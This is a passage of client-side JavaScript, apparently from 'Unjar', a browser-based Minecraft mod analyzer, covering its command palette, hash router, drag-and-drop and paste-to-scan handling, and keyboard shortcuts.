      shown = items.filter(i => terms.every(t => (i.k + ' ' + i.label).toLowerCase().includes(t))).slice(0, 60);
      if (!q) shown = shown.filter(i => i.k !== 'Class').concat(items.filter(i => i.k === 'Class').slice(0, 8));
      sel = Math.min(sel, Math.max(0, shown.length - 1));
      clear(list);
      shown.forEach((i, n) => list.appendChild(h('div.it' + (n === sel ? '.on' : ''), { on: { mousemove: () => { if (sel !== n) { sel = n; draw(); } }, click: () => go(i) } }, h('span.k', i.k), h('span', { style: { overflow: 'hidden', textOverflow: 'ellipsis', whiteSpace: 'nowrap' } }, i.label), i.d ? h('span.d', i.d) : null)));
      if (!shown.length) list.appendChild(h('div.empty', 'No matches'));
      const on = list.querySelector('.on'); if (on) on.scrollIntoView({ block: 'nearest' });
    };
    const close = () => scrim.remove();
    const go = i => { close(); i.run(); };
    input.addEventListener('input', () => { sel = 0; draw(); });
    input.addEventListener('keydown', e => {
      if (e.key === 'ArrowDown') { sel = Math.min(sel + 1, shown.length - 1); draw(); e.preventDefault(); }
      else if (e.key === 'ArrowUp') { sel = Math.max(sel - 1, 0); draw(); e.preventDefault(); }
      else if (e.key === 'Enter') { if (shown[sel]) go(shown[sel]); }
      else if (e.key === 'Escape') close();
    });
    const scrim = h('div.scrim', { on: { mousedown: e => { if (e.target === scrim) close(); } } }, h('div.pal', input, list));
    document.body.appendChild(scrim); draw(); input.focus();
  }

  // ------------------------------------------------------------------ router
  function route() {
    const parts = location.hash.replace(/^#\/?/, '').split('/');
    markNav();
    const tabSwitch = parts[0] === 'report' && state.rendered === state.report && $('#tabbody');
    if (!tabSwitch) { window.scrollTo(0, 0); if (state.stuckOff) { state.stuckOff(); state.stuckOff = null; } if (parts[0] !== 'report') state.rendered = null; }
    switch (parts[0]) {
      case '': renderHome(); break;
      case 'scan': if (!$('.scan2') && !$('.scan')) { location.hash = state.report ? '#/report' : '#/'; } break;
      case 'report': renderReport(parts[1] || 'overview'); break;
      case 'rules': renderRules(); break;
      case 'families': renderFamilies(); break;
      case 'versions': renderVersions(); break;
      case 'docs': renderDocs(parts[1]); break;
      case 'history': renderHistory(); break;
      default: renderHome();
    }
    document.title = state.report && parts[0] === 'report' ? state.report.file + ' · Unjar' : 'Unjar · Minecraft mod analyzer';
  }

  // ------------------------------------------------------------------ global events
  function globals() {
    const veil = h('div.dropveil', h('div', icon('upload'), h('div', 'Drop to scan'), h('div.dim', { style: { fontSize: '13px' } }, 'The file stays on your computer')));
    document.body.appendChild(veil);
    let depth = 0;
    window.addEventListener('dragenter', e => { if (e.dataTransfer && Array.from(e.dataTransfer.types).includes('Files')) { depth++; if (!$('.slot.over')) veil.classList.add('on'); } });
    window.addEventListener('dragleave', () => { depth = Math.max(0, depth - 1); if (!depth) veil.classList.remove('on'); });
    window.addEventListener('dragover', e => e.preventDefault());
    window.addEventListener('drop', e => { e.preventDefault(); depth = 0; veil.classList.remove('on'); const f = e.dataTransfer && e.dataTransfer.files[0]; if (f) scanFile(f); });
    document.addEventListener('keydown', e => {
      const typing = /^(INPUT|TEXTAREA|SELECT)$/.test(document.activeElement && document.activeElement.tagName);
      if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'k') { e.preventDefault(); openPalette(); }
      else if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'o') { e.preventDefault(); pickFile(); }
      else if (!typing && !e.ctrlKey && !e.metaKey && !e.altKey && /^[1-9]$/.test(e.key) && state.report && location.hash.startsWith('#/report') && !$('.scrim')) { const t = TABS[+e.key - 1]; if (t) location.hash = '#/report/' + t[0]; }
    });
    window.addEventListener('hashchange', route);
    window.addEventListener('paste', e => { const f = e.clipboardData && e.clipboardData.files[0]; if (f && /\.(jar|zip|class)$/i.test(f.name)) scanFile(f); });
  }

  header(); globals(); route();
})();
